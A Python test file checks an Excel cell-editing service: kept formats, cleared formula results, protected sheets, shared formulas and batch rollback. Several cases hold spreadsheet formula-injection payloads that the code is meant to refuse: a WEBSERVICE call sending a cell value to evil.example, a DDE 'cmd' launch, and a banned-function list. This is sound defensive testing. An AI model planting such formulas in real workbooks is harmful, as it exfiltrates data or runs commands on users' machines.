"""Cell edits in Excel files: what changes, what must not, and which edits are turned down."""

from __future__ import annotations

import io
import zipfile
from datetime import date
from pathlib import Path

import openpyxl
import pytest
from edge_api.office import xlsx_formulas as xf
from edge_api.office.office_xml import CannotEdit
from edge_api.office.xlsx_review import applying, listing
from edge_api.office.xlsx_review import numbers as xlsx_review_numbers
from openpyxl.styles import Font, Protection
from openpyxl.worksheet.table import Table

FIXTURE = Path(__file__).parents[1] / "fixtures" / "office" / "tool-model.xlsx"


def _save(wb) -> bytes:
    out = io.BytesIO()
    wb.save(out)
    return out.getvalue()


def _load(data: bytes, **kw):
    return openpyxl.load_workbook(io.BytesIO(data), **kw)


def _edit(ref, old, new, **kw):
    return {"comment_id": "cmt_1", "ref": ref, "old": old, "new": new, **kw}


@pytest.fixture(scope="module")
def model() -> bytes:
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.title = "Model"
    ws.append(["Issuer", "Gross", "Margin", "Net", "Reviewed"])
    ws.append(["Northwind", 25, 0.18, "=B2-10", date(2026, 3, 31)])
    ws.append(["Harbor", 40, 0.22, "=B3-5", date(2026, 4, 30)])
    ws.append(["Total", "=SUM(B2:B3)", None, "=SUM(D2:D3)"])
    ws["B2"].font = Font(bold=True, color="FF0000FF")
    ws["B2"].number_format = "#,##0.0"
    ws["C2"].number_format = ws["C3"].number_format = "0.0%"
    ws["A7"], ws["A8"] = "A long note about leverage at close.", True
    ws.merge_cells("A10:B10")
    ws["A10"] = "Merged"
    other = wb.create_sheet("It's a summary")
    other["A1"] = "=Model!B4*2"
    other["A2"] = "=1+1"
    hidden = wb.create_sheet("Secret")
    hidden["A1"], hidden.sheet_state = 1, "hidden"
    wb.defined_names["Limit"] = openpyxl.workbook.defined_name.DefinedName("Limit", attr_text="Model!$B$2")
    return _save(wb)


def _with_results(data: bytes) -> bytes:
    """The same workbook with a saved result in every formula cell, as Excel leaves it."""
    src, out = zipfile.ZipFile(io.BytesIO(data)), io.BytesIO()
    with zipfile.ZipFile(out, "w") as zf:
        for n in src.namelist():
            raw = src.read(n)
            if n.startswith("xl/worksheets/"):
                raw = (
                    raw.replace(b"<v />", b"<v>77</v>")
                    .replace(b"<v></v>", b"<v>77</v>")
                    .replace(b"<v/>", b"<v>77</v>")
                )
            zf.writestr(n, raw)
    return out.getvalue()


def test_cells_are_listed_as_a_person_would_type_them(model):
    blocks, partial = listing.list_blocks(model)
    got = {b["ref"]: b["text"] for b in blocks}
    assert (
        not partial and got["Model!B2"] == "25" and got["Model!C2"] == "0.18" and got["Model!D2"] == "=B2-10"
    )
    assert (
        got["Model!E2"] == "2026-03-31"
        and got["Model!A8"] == "TRUE"
        and got["It's a summary!A1"] == "=Model!B4*2"
    )
    assert not [r for r in got if r.startswith("Secret")]


def test_edits_keep_kinds_and_formats_and_clear_only_results_that_changed(model):
    data = _with_results(model)
    new, out = applying.apply_edits(
        data,
        [
            _edit("Model!B2", "25.0", "$27.5"),
            _edit("Model!C3", "22%", "24%"),
            _edit("Model!E3", "2026-04-30", "2026-05-15"),
            _edit("Model!A7", "leverage at close", "leverage at year end"),
            _edit("Model!D3", "=B3-5", "=ROUND(B3-6,1)"),
            _edit("Model!A8", "TRUE", "FALSE"),
            _edit("Model!F2", "", "12"),
            _edit("Model!A20", "", "Added below"),
        ],
    )
    assert [o["status"] for o in out] == ["applied"] * 8, out
    ws = _load(new)["Model"]
    assert ws["B2"].value == 27.5 and ws["B2"].number_format == "#,##0.0" and ws["B2"].font.bold
    assert ws["C3"].value == pytest.approx(0.24) and ws["C3"].number_format == "0.0%"
    assert ws["E3"].value.date() == date(2026, 5, 15)
    assert ws["A7"].value == "A long note about leverage at year end." and ws["A8"].value is False
    assert ws["D3"].value == "=ROUND(B3-6,1)" and ws["F2"].value == 12 and ws["A20"].value == "Added below"
    assert ws.dimensions.endswith("20") and out[4]["before"] == "=B3-5 (gave 77)"
    held = _load(new, data_only=True)
    assert [held["Model"][c].value for c in ("D2", "B4", "D4")] == [None] * 3 and held["It's a summary"][
        "A1"
    ].value is None
    assert held["It's a summary"]["A2"].value == 77
    assert _load(new).calculation.fullCalcOnLoad
    before, after = zipfile.ZipFile(io.BytesIO(data)), zipfile.ZipFile(io.BytesIO(new))
    assert before.read("xl/styles.xml") == after.read("xl/styles.xml") and before.read(
        "xl/worksheets/sheet3.xml"
    ) == after.read("xl/worksheets/sheet3.xml")


def test_edits_that_must_not_go_in(model):
    cases = [
        (_edit("Model!B2", "26", "27"), "no longer there"),
        (_edit("Model!B99", "5", "6"), "no longer there"),
        (_edit("Nope!B2", "25", "26"), "no longer there"),
        (_edit("Secret!A1", "1", "2"), "no longer there"),
        (_edit("Model!B2", "25", "25"), "already says"),
        (_edit("Model!B10", "", "x"), "merged cell"),
        (_edit("Model!B2", "25", "26", action="insert_after"), "can't be added"),
        (_edit("Model!D2", "=B2-10", '=WEBSERVICE("https://evil.example/?x="&B2)'), "WEBSERVICE"),
        (_edit("Model!D2", "=B2-10", '=HYPERLINK("https://evil.example","x")'), "HYPERLINK"),
        (_edit("Model!D2", "=B2-10", "=cmd|' /C calc'!A0"), ""),
        (_edit("Model!D2", "=B2-10", "=[other.xlsx]Sheet1!A1"), ""),
        (_edit("Model!D2", "=B2-10", "=SUM(B2:B3"), "can read"),
        (_edit("Model!D2", "=B2-10", "=Missing!A1"), "doesn't have"),
        (_edit("Model!D2", "=B2-10", "=B2-Unknown_Name"), "doesn't have"),
    ]
    for edit, why in cases:
        same, (o,) = applying.apply_edits(model, [edit])
        assert o["status"] == "refused" and why in o["reason"], (edit, o)
        assert same is model
    _new, out = applying.apply_edits(
        model,
        [
            _edit("Model!B2", "25", "26"),
            _edit("Model!B2", "25", "27"),
            _edit("Model!D2", "=B2-10", "=B2-Limit"),
        ],
    )
    assert [o["status"] for o in out] == ["applied", "refused", "applied"]


def test_formula_rules():
    ok = [
        "=SUM(B2:B10)",
        "=IFERROR(B7/C7,0)",
        "=_xlfn.XLOOKUP(A1,B:B,C:C)",
        "=NPV(0.08,'My Sheet'!B2:B6)",
        '=IF(A1>0,"a|b","[c]")',
        "=50%*A1",
        "=-A1",
        "=LET(x,A1,x*2)",
    ]
    bad = [
        "=EXEC(1)",
        '=CALL("k","w")',
        '=RTD("a",,"b")',
        "=INDIRECT(A1)",
        '=IMAGE("https://x")',
        "=Table1[Col]",
        "=",
        "=)",
        "=A1 B(",
        "=SUM(" * 80,
    ]
    assert [f for f in ok if xf.problem(f, {"My Sheet"}, set())] == []
    assert [f for f in bad if not xf.problem(f, {"My Sheet"}, set())] == []


def test_shared_and_array_formulas():
    """A shared formula stays right for its neighbours when one cell changes; array formulas are left alone."""
    wb = openpyxl.Workbook()
    ws = wb.active
    for r in range(1, 5):
        ws.cell(r, 1, r)
    raw = _save(wb)
    src, out = zipfile.ZipFile(io.BytesIO(raw)), io.BytesIO()
    with zipfile.ZipFile(out, "w") as zf:
        for n in src.namelist():
            x = src.read(n).decode()
            if n.endswith("sheet1.xml"):
                x = x.replace(
                    '<c r="A1" t="n"><v>1</v></c>',
                    '<c r="A1"><v>1</v></c><c r="B1"><f t="shared" ref="B1:B3" si="0">A1*$A$4</f><v>4</v></c><c r="D1"><f t="array" ref="D1:D2">A1:A2*2</f><v>2</v></c>',
                )
                x = x.replace(
                    '<c r="A2" t="n"><v>2</v></c>',
                    '<c r="A2"><v>2</v></c><c r="B2"><f t="shared" si="0"/><v>8</v></c><c r="D2"><v>4</v></c>',
                )
                x = x.replace(
                    '<c r="A3" t="n"><v>3</v></c>',
                    '<c r="A3"><v>3</v></c><c r="B3"><f t="shared" si="0"/><v>12</v></c>',
                )
            zf.writestr(n, x)
    data = out.getvalue()
    got = {b["ref"]: b["text"] for b in listing.list_blocks(data)[0]}
    assert got["Sheet!B2"] == "=A2*$A$4" and got["Sheet!B3"] == "=A3*$A$4"
    new, res = applying.apply_edits(
        data,
        [_edit("Sheet!B1", "=A1*$A$4", "=A1*5"), _edit("Sheet!D2", "4", "5"), _edit("Sheet!A1", "1", "9")],
    )
    assert [o["status"] for o in res] == ["applied", "refused", "applied"]
    ws, held = _load(new)["Sheet"], _load(new, data_only=True)["Sheet"]
    assert (ws["B1"].value, ws["B2"].value, ws["B3"].value) == ("=A1*5", "=A2*$A$4", "=A3*$A$4")
    assert held["B2"].value == 8 and held["D1"].value is None and held["D2"].value is None


def test_protected_sheets_and_table_headings():
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.append(["Name", "Value"])
    ws.append(["a", 1])
    ws.add_table(Table(displayName="T1", ref="A1:B2"))
    locked = wb.create_sheet("Locked")
    locked["A1"], locked["A2"] = 1, 2
    locked["A2"].protection = Protection(locked=False)
    locked.protection.sheet = True
    data = _save(wb)
    _new, out = applying.apply_edits(
        data,
        [
            _edit("Sheet!B1", "Value", "Amount"),
            _edit("Sheet!B2", "1", "3"),
            _edit("Locked!A1", "1", "3"),
            _edit("Locked!A2", "2", "3"),
        ],
    )
    assert [o["status"] for o in out] == ["refused", "applied", "refused", "applied"]


def test_large_workbooks_show_the_rows_around_the_comments():
    wb = openpyxl.Workbook()
    ws = wb.active
    for r in range(1, 1201):
        ws.append([f"row {r}", r, r, r, r, r])
    data = _save(wb)
    blocks, partial = listing.list_blocks(data, near=[("Sheet", "B700:C701")])
    rows = {int(b["ref"][7:]) for b in blocks}
    assert partial and {1, 685, 700, 716} <= rows and 500 not in rows


def test_files_from_the_office_tool_and_damaged_files():
    data = FIXTURE.read_bytes()
    blocks, _ = listing.list_blocks(data)
    texts = {b["text"]: b["ref"] for b in blocks}
    new, out = applying.apply_edits(
        data, [_edit(texts["25"], "25.0", "30"), _edit(texts["=B7-10"], "=B7-10", "=B7-12")]
    )
    assert {o["status"] for o in out} == {"applied"}
    sheet, ref = texts["25"].split("!")
    assert _load(new)[sheet][ref].value == 30
    for bad in (b"", b"PK\x03\x04", data[:400]):
        with pytest.raises(CannotEdit):
            listing.list_blocks(bad)


def test_overflow_number_and_bad_edits_do_not_sink_the_batch(model):
    """Non-finite numbers like '1e500' and malformed edits are refused individually while valid edits succeed."""
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.title = "Model"
    ws["B2"] = 25
    ws["B3"] = 40
    ws["B4"] = 10
    ws["A5"] = "note"
    data = _save(wb)

    new, out = applying.apply_edits(
        data,
        [
            {"comment_id": "cmt_1", "ref": "Model!B2", "old": "25", "new": "1e500"},
            {"comment_id": "cmt_2", "ref": "Model!B3", "old": "40", "new": "42"},
            {"comment_id": "cmt_3", "ref": "Model!B4", "old": "10", "new": "1e20"},
            {"comment_id": "cmt_4", "ref": "Model!B4", "old": "10", "new": "9", "action": "bogus"},
            "not-a-dict",
            {"ref": "Model!A5", "old": "note", "new": "updated note"},
        ],
    )
    assert len(out) == 6
    assert out[0]["status"] == "refused" and "too large" in out[0]["reason"]
    assert out[1]["status"] == "applied"
    assert out[2]["status"] == "applied"
    assert out[3]["status"] == "refused"
    assert out[4]["status"] == "refused" and out[4]["reason"]
    assert out[5]["status"] == "applied"
    ws_after = _load(new)["Model"]
    assert ws_after["B2"].value == 25
    assert ws_after["B3"].value == 42
    assert ws_after["B4"].value == pytest.approx(1e20)
    assert ws_after["A5"].value == "updated note"

    same, (single,) = applying.apply_edits(model, [_edit("Model!B2", "25", "-1e500")])
    assert same is model and single["status"] == "refused" and single["reason"]
    assert (
        xlsx_review_numbers.parse_number("1e500") is None
        and xlsx_review_numbers.parse_number("-1e309") is None
    )


def test_bad_edit_rollback_preserves_sheet_when_writer_fails(model, monkeypatch):
    """Even an unexpected per-edit write error refuses only that edit and leaves prior and later edits intact."""
    real_write = applying._write

    def flaky(book, node, new, was):
        if new == "999":
            raise OverflowError("simulated write failure")
        return real_write(book, node, new, was)

    monkeypatch.setattr(applying, "_write", flaky)
    new, out = applying.apply_edits(
        model,
        [
            _edit("Model!B2", "25", "28"),
            _edit("Model!B3", "40", "999"),
            _edit("Model!F2", "", "999"),
            _edit("Model!A7", "leverage at close", "leverage at exit"),
        ],
    )
    assert [o["status"] for o in out] == ["applied", "refused", "refused", "applied"]
    assert "simulated write failure" in out[1]["reason"] and "simulated write failure" in out[2]["reason"]
    ws = _load(new)["Model"]
    assert ws["B2"].value == 28 and ws["B3"].value == 40 and ws["F2"].value is None
    assert ws["A7"].value == "A long note about leverage at exit."
